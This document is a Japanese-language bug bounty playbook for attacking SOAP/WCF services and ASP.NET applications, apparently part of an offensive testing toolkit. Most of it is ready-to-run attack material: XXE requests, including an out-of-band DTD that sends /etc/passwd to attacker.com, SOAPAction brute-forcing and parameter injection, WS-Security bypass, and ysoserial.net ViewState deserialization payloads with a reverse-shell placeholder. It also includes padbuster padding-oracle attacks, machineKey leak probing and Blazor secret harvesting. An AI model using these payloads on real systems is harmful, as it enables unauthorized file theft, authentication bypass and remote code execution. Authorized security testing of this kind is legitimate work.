# SOAPwn / .NET Framework Exploitation パターン

## 概要

PortSwigger Top 10 Web Hacking Techniques 2025 #5 にランクインした攻撃カテゴリ。SOAP/WCF サービスと .NET Framework 固有の脆弱性を組み合わせた攻撃面は、レガシーシステムが多いエンタープライズ環境において依然として重大なリスクをもたらす。特に ViewState デシリアライゼーション、SOAP エンドポイントの XXE、.NET リモーティングのデシリアライゼーションが高報奨金の対象となる。

---

## 1. SOAP 攻撃

### 1.1 WSDL 取得によるエンドポイント列挙

WSDL (Web Services Description Language) ファイルはサービスの全メソッド、パラメータ型、エンドポイント URL を公開する。

```bash
# WSDL の自動探索
WSDL_PATHS=(
  "?wsdl"
  "?singleWsdl"
  "?WSDL"
  "?disco"
  "/Service.asmx?wsdl"
  "/Service.svc?wsdl"
  "/Service.svc?singleWsdl"
  "/ws/Service?wsdl"
  "/services?wsdl"
  "/webservice?wsdl"
  "/_vti_bin/Lists.asmx?wsdl"
  "/_vti_bin/SiteData.asmx?wsdl"
)

for path in "${WSDL_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com/${path}")
  if [[ "$STATUS" == "200" ]]; then
    echo "[FOUND] WSDL at: https://target.com/${path}"
    curl -s "https://target.com/${path}" > "wsdl_$(echo "$path" | tr '/?&' '_').xml"
  fi
done

# WSDL からメソッド名を抽出
grep -oP 'name="\K[^"]+' wsdl_*.xml | sort -u

# WCF サービスのメタデータ取得
curl -s "https://target.com/Service.svc?wsdl" | xmllint --format -

# .asmx サービスのテストページ（情報漏洩）
curl -s "https://target.com/Service.asmx" | grep -oP 'href="\K[^"]+'
```

### 1.2 XML External Entity (XXE) via SOAP

SOAP リクエストは XML ベースのため、XXE 攻撃の格好の標的となる。

```http
POST /Service.asmx HTTP/1.1
Host: target.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target.com/GetUser"

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:GetUser>
      <ns:username>&xxe;</ns:username>
    </ns:GetUser>
  </soap:Body>
</soap:Envelope>
```

```http
POST /Service.svc HTTP/1.1
Host: target.com
Content-Type: application/soap+xml; charset=utf-8

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/xxe-callback">
]>
<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:ProcessData>
      <ns:input>&xxe;</ns:input>
    </ns:ProcessData>
  </soap:Body>
</soap:Envelope>
```

```http
<!-- OOB (Out-of-Band) XXE for blind exfiltration -->
POST /Service.asmx HTTP/1.1
Host: target.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target.com/GetUser"

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
  %send;
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:GetUser>
      <ns:username>test</ns:username>
    </ns:GetUser>
  </soap:Body>
</soap:Envelope>
```

```xml
<!-- evil.dtd (attacker server) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
```

### 1.3 SOAP Action ヘッダー操作

SOAPAction ヘッダーを改竄して、異なるメソッドや権限チェックのバイパスを試みる。

```http
<!-- 通常リクエスト -->
POST /Service.asmx HTTP/1.1
Host: target.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target.com/GetPublicData"

<!-- SOAPAction を変更して管理者メソッドを呼び出し -->
POST /Service.asmx HTTP/1.1
Host: target.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target.com/GetAllUsers"

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:GetPublicData/>
  </soap:Body>
</soap:Envelope>
```

```bash
# SOAPAction ブルートフォース
METHODS=(
  "GetAllUsers" "DeleteUser" "UpdateRole" "GetConfig"
  "ExportData" "ImportData" "ResetPassword" "CreateAdmin"
  "GetSystemInfo" "ExecuteCommand" "RunQuery" "GetLogs"
)

for method in "${METHODS[@]}"; do
  RESP=$(curl -s -w "\n%{http_code}" \
    -H "Content-Type: text/xml; charset=utf-8" \
    -H "SOAPAction: \"http://target.com/${method}\"" \
    -d '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body/></soap:Envelope>' \
    "https://target.com/Service.asmx")
  CODE=$(echo "$RESP" | tail -1)
  BODY=$(echo "$RESP" | sed '$d')
  if [[ "$CODE" != "500" && "$CODE" != "404" ]]; then
    echo "[HIT] SOAPAction=${method} Status=${CODE}"
    echo "$BODY" | head -5
  fi
done
```

### 1.4 SOAP パラメータインジェクション

XML ノードの追加や改竄によるパラメータ汚染。

```http
<!-- 正規リクエスト -->
POST /Service.asmx HTTP/1.1
Host: target.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target.com/UpdateProfile"

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:UpdateProfile>
      <ns:name>Alice</ns:name>
      <ns:email>alice@example.com</ns:email>
    </ns:UpdateProfile>
  </soap:Body>
</soap:Envelope>

<!-- パラメータインジェクション: role ノードを追加 -->
POST /Service.asmx HTTP/1.1
Host: target.com
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://target.com/UpdateProfile"

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:UpdateProfile>
      <ns:name>Alice</ns:name>
      <ns:email>alice@example.com</ns:email>
      <ns:role>admin</ns:role>
      <ns:isAdmin>true</ns:isAdmin>
    </ns:UpdateProfile>
  </soap:Body>
</soap:Envelope>
```

```http
<!-- XML ノード複製による優先度悪用 -->
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"
               xmlns:ns="http://target.com/">
  <soap:Body>
    <ns:Transfer>
      <ns:amount>100</ns:amount>
      <ns:toAccount>attacker_account</ns:toAccount>
      <ns:amount>0.01</ns:amount>
    </ns:Transfer>
  </soap:Body>
</soap:Envelope>
```

### 1.5 WS-Security トークン改竄

```http
<!-- WS-Security ヘッダー付きリクエスト -->
POST /Service.svc HTTP/1.1
Host: target.com
Content-Type: application/soap+xml; charset=utf-8

<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"
               xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
               xmlns:wsu="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-utility-1.0.xsd">
  <soap:Header>
    <wsse:Security>
      <!-- Timestamp 改竄: 有効期限を未来に設定 -->
      <wsu:Timestamp wsu:Id="TS-1">
        <wsu:Created>2025-01-01T00:00:00Z</wsu:Created>
        <wsu:Expires>2099-12-31T23:59:59Z</wsu:Expires>
      </wsu:Timestamp>
      <!-- UsernameToken: パスワードなし or 空パスワード -->
      <wsse:UsernameToken>
        <wsse:Username>admin</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"></wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <ns:AdminOperation xmlns:ns="http://target.com/"/>
  </soap:Body>
</soap:Envelope>
```

```bash
# WS-Security トークンの署名を削除して送信
# 署名検証が行われていない場合、認証バイパスが可能
curl -s -X POST \
  -H "Content-Type: application/soap+xml; charset=utf-8" \
  -d @soap_no_signature.xml \
  "https://target.com/Service.svc"
```

---

## 2. .NET Framework 固有の脆弱性

### 2.1 ViewState デシリアライゼーション

#### __VIEWSTATE パラメータの仕組み

ASP.NET WebForms は __VIEWSTATE パラメータでサーバー側の状態をクライアントに保持させる。MAC (Message Authentication Code) が無効な場合や鍵が漏洩した場合、任意のデシリアライゼーションペイロードを注入できる。

```bash
# ViewState の存在確認
curl -s "https://target.com/page.aspx" | grep -oP '__VIEWSTATE[^"]*"[^"]*"'

# ViewState のデコード（Base64）
echo "<viewstate_value>" | base64 -d | xxd | head -20

# ViewState の MAC 有無を確認
# MAC 付き: 末尾に 20 バイトの HMAC-SHA1 または 32 バイトの HMAC-SHA256
echo "<viewstate_value>" | base64 -d | wc -c

# __EVENTVALIDATION の確認
curl -s "https://target.com/page.aspx" | grep -oP '__EVENTVALIDATION[^"]*"[^"]*"'
```

#### MAC 無効化時の任意コード実行

```xml
<!-- web.config で MAC が無効化されている場合 -->
<!-- enableViewStateMac="false" -->

<!-- 以下の条件で ViewState RCE が可能:
  1. enableViewStateMac="false" (ASP.NET < 4.5.2)
  2. ViewState MAC キーが漏洩
  3. machineKey が web.config に平文で記載
-->
```

#### ysoserial.net ペイロード生成

```bash
# ysoserial.net のインストール (Windows/.NET Framework 環境)
# https://github.com/pwntester/ysoserial.net

# ActivitySurrogateSelector ガジェットチェーン
ysoserial.exe -g ActivitySurrogateSelector -f ObjectStateFormatter -c "whoami" -o base64

# TextFormattingRunProperties ガジェット
ysoserial.exe -g TextFormattingRunProperties -f ObjectStateFormatter -c "ping attacker.com" -o base64

# TypeConfuseDelegate ガジェット
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -c "cmd /c calc" -o base64

# ViewState 用のペイロード生成（キー既知の場合）
ysoserial.exe -p ViewState \
  -g TextFormattingRunProperties \
  -c "powershell -e <base64_encoded_reverse_shell>" \
  --validationalg="SHA1" \
  --validationkey="<validation_key_hex>" \
  --generator="<generator_value>" \
  --viewstateuserkey="" \
  --isdebug

# Linux 環境での代替: ysoserial.net を mono で実行
mono ysoserial.exe -g TextFormattingRunProperties -f ObjectStateFormatter -c "id" -o base64
```

#### ViewState 暗号化キーの漏洩パス

```bash
# machineKey が含まれる可能性のあるファイル
KEY_LEAK_PATHS=(
  "/web.config"
  "/Web.config"
  "/web.config.bak"
  "/web.config.old"
  "/web.config.txt"
  "/.git/HEAD"  # Git 経由で web.config が取得可能
  "/applicationhost.config"
  "/machine.config"
  "/%2e%2e/web.config"  # パストラバーサル
  "/WEB-INF/web.config"
  "/_vti_pvt/service.cnf"
)

for path in "${KEY_LEAK_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com${path}")
  if [[ "$STATUS" == "200" ]]; then
    echo "[LEAK] Potential config at: https://target.com${path}"
  fi
done

# レスポンスから machineKey を抽出
curl -s "https://target.com/web.config" | grep -i "machineKey"
# <machineKey validationKey="..." decryptionKey="..." validation="SHA1" decryption="AES" />
```

### 2.2 .NET リモーティング攻撃

#### BinaryFormatter デシリアライゼーション

```bash
# .NET Remoting エンドポイントの検出
REMOTING_PATHS=(
  "/remoting"
  "/remote"
  "/RemoteObject.rem"
  "/RemotingService.soap"
  "/.rem"
  "/.soap"
)

for path in "${REMOTING_PATHS[@]}"; do
  RESP=$(curl -s -w "\n%{http_code}" "https://target.com${path}")
  CODE=$(echo "$RESP" | tail -1)
  if [[ "$CODE" != "404" && "$CODE" != "403" ]]; then
    echo "[FOUND] Remoting endpoint: ${path} (${CODE})"
  fi
done
```

```python
#!/usr/bin/env python3
"""BinaryFormatter デシリアライゼーション検出"""
import socket
import struct

def check_binary_formatter(host, port, path="/remoting"):
    """BinaryFormatter を使った .NET Remoting の検出"""
    # .NET Remoting の TCP チャネルプロトコル
    # ヘッダー: ".NET" マジックバイト
    magic = b'\x2e\x4e\x45\x54'  # .NET

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    try:
        sock.connect((host, port))
        sock.send(magic + b'\x01\x00\x00\x00')
        resp = sock.recv(1024)
        if b'.NET' in resp:
            print(f"[VULN] BinaryFormatter remoting detected on {host}:{port}")
            return True
    except Exception as e:
        print(f"[INFO] {e}")
    finally:
        sock.close()
    return False

check_binary_formatter("target.com", 9090)
```

### 2.3 ASP.NET パディングオラクル

```bash
# WebResource.axd / ScriptResource.axd の検出
curl -s -o /dev/null -w "%{http_code}" \
  "https://target.com/WebResource.axd?d=test"
curl -s -o /dev/null -w "%{http_code}" \
  "https://target.com/ScriptResource.axd?d=test"

# パディングオラクルの判定
# 不正なパディング → 500 Internal Server Error
# 正しいパディング（不正なデータ） → 200 or 404
# この差異を利用して暗号文を復号可能

# padbuster での攻撃
# ScriptResource.axd の暗号文をターゲットにする場合
padbuster "https://target.com/ScriptResource.axd?d=ENCRYPTED_VALUE" \
  "ENCRYPTED_VALUE" 16 \
  -encoding 3 \
  -cookies "ASP.NET_SessionId=SESSION_VALUE"

# ViewState の復号
padbuster "https://target.com/page.aspx" \
  "VIEWSTATE_VALUE" 16 \
  -post "__VIEWSTATE=VIEWSTATE_VALUE&__EVENTTARGET=&__EVENTARGUMENT=" \
  -encoding 0
```

```python
#!/usr/bin/env python3
"""ASP.NET パディングオラクル検出スクリプト"""
import requests
import base64
import sys

def detect_padding_oracle(url, param_name="d"):
    """パディングオラクルの存在を検出"""
    # テスト用の暗号文（16バイト = 1ブロック）
    test_values = [
        base64.b64encode(b'\x00' * 16).decode(),
        base64.b64encode(b'\x01' * 16).decode(),
        base64.b64encode(b'\xff' * 16).decode(),
    ]

    responses = {}
    for val in test_values:
        try:
            r = requests.get(url, params={param_name: val}, timeout=10)
            responses[val] = r.status_code
        except requests.RequestException as e:
            responses[val] = str(e)

    # 異なるステータスコードが返る場合、パディングオラクルの可能性
    status_codes = set(responses.values())
    if len(status_codes) > 1:
        print(f"[POTENTIAL] Padding oracle detected at {url}")
        for val, code in responses.items():
            print(f"  Input: {val[:20]}... -> Status: {code}")
        return True
    else:
        print(f"[SAFE] No padding oracle at {url} (consistent: {status_codes})")
        return False

detect_padding_oracle("https://target.com/ScriptResource.axd")
detect_padding_oracle("https://target.com/WebResource.axd")
```

### 2.4 Blazor Server/WebAssembly の攻撃面

#### SignalR Hub の列挙と不正呼び出し

```bash
# SignalR エンドポイントの検出
SIGNALR_PATHS=(
  "/_blazor?id=test"
  "/_blazor/negotiate"
  "/hubs"
  "/signalr/negotiate"
  "/signalr/hubs"
  "/chatHub"
  "/notificationHub"
)

for path in "${SIGNALR_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST -H "Content-Type: application/json" \
    "https://target.com${path}")
  if [[ "$STATUS" != "404" ]]; then
    echo "[FOUND] SignalR endpoint: ${path} (${STATUS})"
  fi
done
```

```python
#!/usr/bin/env python3
"""SignalR Hub の列挙と不正呼び出し"""
import asyncio
import json

try:
    from signalrcore.hub_connection_builder import HubConnectionBuilder
    HAS_SIGNALR = True
except ImportError:
    HAS_SIGNALR = False
    print("[WARN] pip install signalrcore が必要です")

def enumerate_signalr_hub(url):
    """SignalR Hub に接続してメソッドを探索"""
    if not HAS_SIGNALR:
        return

    hub = HubConnectionBuilder()\
        .with_url(url)\
        .with_automatic_reconnect({"type": "raw", "keep_alive_interval": 10})\
        .build()

    # 一般的な Hub メソッド名を試行
    methods = [
        "SendMessage", "GetUsers", "GetAllData",
        "UpdateUser", "DeleteUser", "ExecuteCommand",
        "GetConfig", "SetConfig", "AdminAction",
        "UploadFile", "DownloadFile"
    ]

    hub.start()

    for method in methods:
        try:
            result = hub.send(method, [])
            print(f"[HIT] Hub method '{method}' accepted")
        except Exception as e:
            if "not found" not in str(e).lower():
                print(f"[INTERESTING] Method '{method}': {e}")

    hub.stop()

enumerate_signalr_hub("https://target.com/_blazor")
```

#### WebAssembly のリバースエンジニアリング

```bash
# Blazor WebAssembly のアセンブリ取得
# _framework/blazor.boot.json にすべての DLL 一覧がある
curl -s "https://target.com/_framework/blazor.boot.json" | python3 -m json.tool

# DLL の一括ダウンロード
curl -s "https://target.com/_framework/blazor.boot.json" | \
  python3 -c "
import json, sys
data = json.load(sys.stdin)
assemblies = data.get('resources', {}).get('assembly', {})
for name in assemblies:
    print(name)
" | while read dll; do
  curl -s "https://target.com/_framework/${dll}" -o "${dll}"
  echo "[DL] ${dll}"
done

# DLL の逆コンパイル（ILSpy / dnSpy / dotPeek）
# Linux: ilspycmd
ilspycmd -p -o ./decompiled/ ./TargetApp.dll

# 逆コンパイルされたコードからシークレットを検索
grep -rn "ApiKey\|Secret\|Password\|ConnectionString\|Bearer" ./decompiled/
```

---

## 3. 検出ロジック

### 3.1 テクノロジーフィンガープリント

```bash
# ASP.NET 検出の正規表現パターン
# レスポンスヘッダー
grep -iP 'X-AspNet-Version:\s*[\d.]+' headers.txt
grep -iP 'X-AspNetMvc-Version:\s*[\d.]+' headers.txt
grep -iP 'X-Powered-By:\s*ASP\.NET' headers.txt
grep -iP 'Set-Cookie:.*ASP\.NET_SessionId' headers.txt
grep -iP 'Set-Cookie:.*\.ASPXAUTH' headers.txt

# レスポンスボディ
grep -iP '__VIEWSTATE' body.html
grep -iP '__VIEWSTATEGENERATOR' body.html
grep -iP '__EVENTVALIDATION' body.html
grep -iP '__EVENTTARGET' body.html
grep -iP 'WebResource\.axd' body.html
grep -iP 'ScriptResource\.axd' body.html
```

```python
#!/usr/bin/env python3
"""ASP.NET / SOAP テクノロジー検出"""
import re
import requests

def detect_aspnet(url):
    """ASP.NET テクノロジーの検出"""
    indicators = {
        "headers": [],
        "body": [],
        "extensions": [],
        "endpoints": []
    }

    try:
        r = requests.get(url, timeout=10, allow_redirects=True)
    except requests.RequestException as e:
        return {"error": str(e)}

    # ヘッダーチェック
    header_patterns = {
        r'X-AspNet-Version': 'ASP.NET Version',
        r'X-AspNetMvc-Version': 'ASP.NET MVC Version',
        r'X-Powered-By.*ASP\.NET': 'X-Powered-By ASP.NET',
        r'ASP\.NET_SessionId': 'ASP.NET Session',
        r'\.ASPXAUTH': 'ASP.NET Auth Cookie',
    }

    for header, value in r.headers.items():
        for pattern, desc in header_patterns.items():
            if re.search(pattern, f"{header}: {value}", re.IGNORECASE):
                indicators["headers"].append({
                    "type": desc,
                    "value": f"{header}: {value}"
                })

    # ボディチェック
    body_patterns = {
        r'__VIEWSTATE': 'ViewState present',
        r'__VIEWSTATEGENERATOR': 'ViewState Generator',
        r'__EVENTVALIDATION': 'Event Validation',
        r'WebResource\.axd': 'WebResource.axd reference',
        r'ScriptResource\.axd': 'ScriptResource.axd reference',
        r'_blazor': 'Blazor detected',
        r'blazor\.boot\.json': 'Blazor WebAssembly',
    }

    for pattern, desc in body_patterns.items():
        if re.search(pattern, r.text, re.IGNORECASE):
            indicators["body"].append(desc)

    # 拡張子チェック
    ext_patterns = ['.aspx', '.asmx', '.svc', '.ashx', '.axd']
    for ext in ext_patterns:
        if ext in url.lower() or ext in r.text.lower():
            indicators["extensions"].append(ext)

    return indicators

result = detect_aspnet("https://target.com")
print(result)
```

### 3.2 自動探索パス一覧

```bash
# ASP.NET / SOAP サービス検出用のワードリスト
ASPNET_PATHS=(
  # SOAP / WCF サービス
  "/Service.asmx"
  "/WebService.asmx"
  "/api.asmx"
  "/ws.asmx"
  "/Service.svc"
  "/DataService.svc"
  "/AuthService.svc"
  "/UserService.svc"
  # ASP.NET ハンドラー
  "/WebResource.axd"
  "/ScriptResource.axd"
  "/Telerik.Web.UI.WebResource.axd"
  # 管理系
  "/elmah.axd"
  "/trace.axd"
  "/Glimpse.axd"
  # Blazor
  "/_blazor"
  "/_framework/blazor.boot.json"
  # SharePoint (ASP.NET ベース)
  "/_vti_bin/Lists.asmx"
  "/_vti_bin/SiteData.asmx"
  "/_vti_bin/Webs.asmx"
  "/_layouts/viewlsts.aspx"
  # 設定ファイル漏洩
  "/web.config"
  "/applicationhost.config"
)

for path in "${ASPNET_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com${path}")
  if [[ "$STATUS" != "404" && "$STATUS" != "000" ]]; then
    echo "[${STATUS}] https://target.com${path}"
  fi
done
```

### 3.3 検出用正規表現パターン集

```python
# ASP.NET 検出用正規表現
DETECTION_REGEX = {
    # ヘッダー
    "aspnet_version":      r'X-AspNet-Version:\s*([\d.]+)',
    "aspnet_mvc_version":  r'X-AspNetMvc-Version:\s*([\d.]+)',
    "powered_by_aspnet":   r'X-Powered-By:\s*ASP\.NET',
    "session_cookie":      r'Set-Cookie:\s*ASP\.NET_SessionId=([^;]+)',
    "auth_cookie":         r'Set-Cookie:\s*\.ASPXAUTH=([^;]+)',

    # HTML/Body
    "viewstate":           r'name="__VIEWSTATE"\s+(?:id="[^"]*"\s+)?value="([^"]*)"',
    "viewstate_generator": r'name="__VIEWSTATEGENERATOR"\s+(?:id="[^"]*"\s+)?value="([^"]*)"',
    "event_validation":    r'name="__EVENTVALIDATION"\s+(?:id="[^"]*"\s+)?value="([^"]*)"',
    "webresource_axd":     r'(WebResource\.axd\?d=[^"&]+)',
    "scriptresource_axd":  r'(ScriptResource\.axd\?d=[^"&]+)',

    # SOAP / WSDL
    "wsdl_reference":      r'<(?:wsdl:)?definitions\s',
    "soap_namespace":      r'xmlns:soap="http://schemas\.xmlsoap\.org/soap/envelope/"',
    "wcf_endpoint":        r'\.svc(?:\?wsdl)?',
    "asmx_endpoint":       r'\.asmx(?:\?wsdl)?',

    # Blazor
    "blazor_server":       r'_blazor\?id=',
    "blazor_wasm":         r'_framework/blazor\.boot\.json',
    "signalr_negotiate":   r'(?:signalr|_blazor)/negotiate',

    # .NET エラー
    "dotnet_error":        r'(?:System\.\w+Exception|Server Error in|Runtime Error)',
    "stack_trace":         r'at\s+\w+\.\w+\.\w+\(.*\)\s+in\s+.*\.cs:line\s+\d+',

    # machineKey
    "machine_key":         r'<machineKey\s+(?:validationKey|decryptionKey)="([A-Fa-f0-9]+)"',

    # Telerik (common ASP.NET component with known vulns)
    "telerik_handler":     r'Telerik\.Web\.UI\.(WebResource|DialogHandler|SpellCheckHandler)',
}
```

---

## 4. テスト手順テンプレート

### フェーズ 1: テクノロジー特定 (ASP.NET バージョン)

```bash
# 1.1 レスポンスヘッダーの確認
curl -sI "https://target.com/" | grep -iE "X-AspNet|X-Powered-By|ASP.NET"

# 1.2 エラーページからバージョン情報
curl -s "https://target.com/nonexistent.aspx" | grep -iP "Version Information|ASP\.NET|\.NET Framework"

# 1.3 拡張子ベースの検出
for ext in aspx asmx svc ashx axd; do
  ffuf -u "https://target.com/FUZZ.${ext}" \
    -w /usr/share/wordlists/common.txt \
    -mc 200,301,302,403 \
    -t 10 -rate 10 2>/dev/null
done

# 1.4 Cookie 名から検出
curl -sI "https://target.com/" | grep -i "Set-Cookie" | grep -iE "ASP\.NET_SessionId|\.ASPXAUTH|__RequestVerificationToken"
```

### フェーズ 2: SOAP/WCF サービス発見

```bash
# 2.1 WSDL エンドポイント探索
for base in Service WebService DataService AuthService API; do
  for ext in asmx svc; do
    URL="https://target.com/${base}.${ext}?wsdl"
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" "$URL")
    if [[ "$STATUS" == "200" ]]; then
      echo "[WSDL FOUND] $URL"
      curl -s "$URL" > "wsdl_${base}_${ext}.xml"
    fi
  done
done

# 2.2 WSDL から操作一覧を抽出
python3 - <<'PYEOF'
import xml.etree.ElementTree as ET
import glob

for wsdl_file in glob.glob("wsdl_*.xml"):
    tree = ET.parse(wsdl_file)
    root = tree.getroot()
    ns = {'wsdl': 'http://schemas.xmlsoap.org/wsdl/'}

    print(f"\n=== {wsdl_file} ===")
    for op in root.iter():
        if 'operation' in op.tag.lower():
            name = op.get('name', 'unknown')
            print(f"  Operation: {name}")
PYEOF

# 2.3 各操作に対して認可テスト
# WSDL で発見した操作を未認証で呼び出し
```

### フェーズ 3: ViewState 分析

```bash
# 3.1 ViewState の取得とデコード
VIEWSTATE=$(curl -s "https://target.com/page.aspx" | \
  grep -oP '__VIEWSTATE.*?value="\K[^"]+')

echo "$VIEWSTATE" | base64 -d > viewstate.bin

# 3.2 ViewState の構造分析
python3 - <<'PYEOF'
import base64
import sys

with open("viewstate.bin", "rb") as f:
    data = f.read()

print(f"Total size: {len(data)} bytes")
print(f"First 20 bytes (hex): {data[:20].hex()}")

# MAC の存在チェック
# ObjectStateFormatter のマジックバイト: FF 01
if data[:2] == b'\xff\x01':
    print("[INFO] ObjectStateFormatter detected (standard)")
elif data[:2] == b'\x1f\x8b':
    print("[INFO] GZip compressed ViewState")

# MAC は通常末尾の 20 バイト (HMAC-SHA1) or 32 バイト (HMAC-SHA256)
print(f"Last 20 bytes (potential MAC): {data[-20:].hex()}")
print(f"Last 32 bytes (potential MAC): {data[-32:].hex()}")
PYEOF

# 3.3 __VIEWSTATEGENERATOR の値を確認
GENERATOR=$(curl -s "https://target.com/page.aspx" | \
  grep -oP '__VIEWSTATEGENERATOR.*?value="\K[^"]+')
echo "Generator: $GENERATOR"
```

### フェーズ 4: デシリアライゼーションテスト

```bash
# 4.1 ViewState MAC 無効化の確認
# 不正な ViewState を送信して応答を観察
# MAC 有効: "Validation of viewstate MAC failed" エラー
# MAC 無効: 別のエラー or 正常処理
curl -s -X POST \
  -d "__VIEWSTATE=$(echo 'AAAA' | base64)&__EVENTTARGET=&__EVENTARGUMENT=" \
  "https://target.com/page.aspx" | \
  grep -iP "MAC failed|viewstate|invalid"

# 4.2 Telerik UI デシリアライゼーション (CVE-2019-18935)
curl -s -o /dev/null -w "%{http_code}" \
  "https://target.com/Telerik.Web.UI.DialogHandler.aspx?dp=1"

# 4.3 Exchange Server の既知の ViewState 攻撃 (CVE-2020-0688)
# Exchange は固定の machineKey を使用する環境が存在
# validationKey と generator が判明すれば RCE が可能
```

### フェーズ 5: 認可テスト

```bash
# 5.1 SOAP メソッドの認可テスト
# 未認証で管理者メソッドを呼び出し
curl -s -X POST \
  -H "Content-Type: text/xml; charset=utf-8" \
  -H 'SOAPAction: "http://target.com/AdminMethod"' \
  -d '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><AdminMethod xmlns="http://target.com/"/></soap:Body></soap:Envelope>' \
  "https://target.com/Service.asmx"

# 5.2 低権限ユーザーで高権限メソッドを呼び出し
# Cookie を低権限ユーザーのセッションに設定して管理者操作を試行

# 5.3 WCF サービスのメタデータ公開確認
curl -s "https://target.com/Service.svc?wsdl" | \
  grep -iP "operation|method|binding" | head -20
```

---

## 5. 報奨金

| 脆弱性 | 深刻度 | 報奨金レンジ | 備考 |
|--------|--------|-------------|------|
| ViewState RCE (MAC 無効/キー漏洩) | Critical | $10,000 - $50,000+ | 即時 RCE のため最高額 |
| BinaryFormatter デシリアライゼーション | Critical | $5,000 - $25,000 | .NET Remoting 経由 |
| SOAP XXE (ファイル読み取り) | High | $3,000 - $15,000 | 読み取り可能な範囲で変動 |
| SOAP XXE (OOB/SSRF) | High | $3,000 - $10,000 | 内部ネットワーク到達で加点 |
| SOAPAction 認可バイパス | High | $2,000 - $10,000 | 影響範囲で変動 |
| ViewState 情報漏洩 | Medium | $1,000 - $5,000 | MAC 無効の報告のみ |
| パディングオラクル | High | $3,000 - $15,000 | Cookie 復号/改竄が可能な場合 |
| SignalR Hub 不正呼び出し | Medium-High | $1,000 - $8,000 | 呼び出し可能なメソッドの影響度 |
| Blazor WASM シークレット漏洩 | Medium | $500 - $3,000 | API キー等の埋め込み |
| WS-Security バイパス | High | $2,000 - $10,000 | 認証完全バイパスの場合 |
| Telerik UI デシリアライゼーション | Critical | $5,000 - $20,000 | CVE-2019-18935 等 |
| WSDL 情報漏洩 | Low-Medium | $200 - $1,000 | 内部 API 構造の暴露 |

---

## 6. ツール/スクリプト連携

```bash
# テクノロジー検出 → SOAP エンドポイント探索 → XXE テスト
./scripts/discovery/tech_detect.sh TARGET_URL
./scripts/scanner/soap_enum.sh TARGET_URL
./scripts/scanner/xxe_check.sh TARGET_URL

# ViewState 分析
./scripts/scanner/viewstate_analyzer.sh TARGET_URL
```

---

## 7. 参考資料

- PortSwigger: "SOAPwn - Extracting and exploiting SOAP-based web services"
- Orange Tsai: "A New Attack Surface on MS Exchange"
- CVE-2020-0688: Microsoft Exchange ViewState RCE
- CVE-2019-18935: Telerik UI for ASP.NET AJAX deserialization
- ysoserial.net: https://github.com/pwntester/ysoserial.net
- 関連パターン: `references/attack_patterns/injection_patterns.md`
- 関連パターン: `references/attack_patterns/framework_specific_patterns.md`
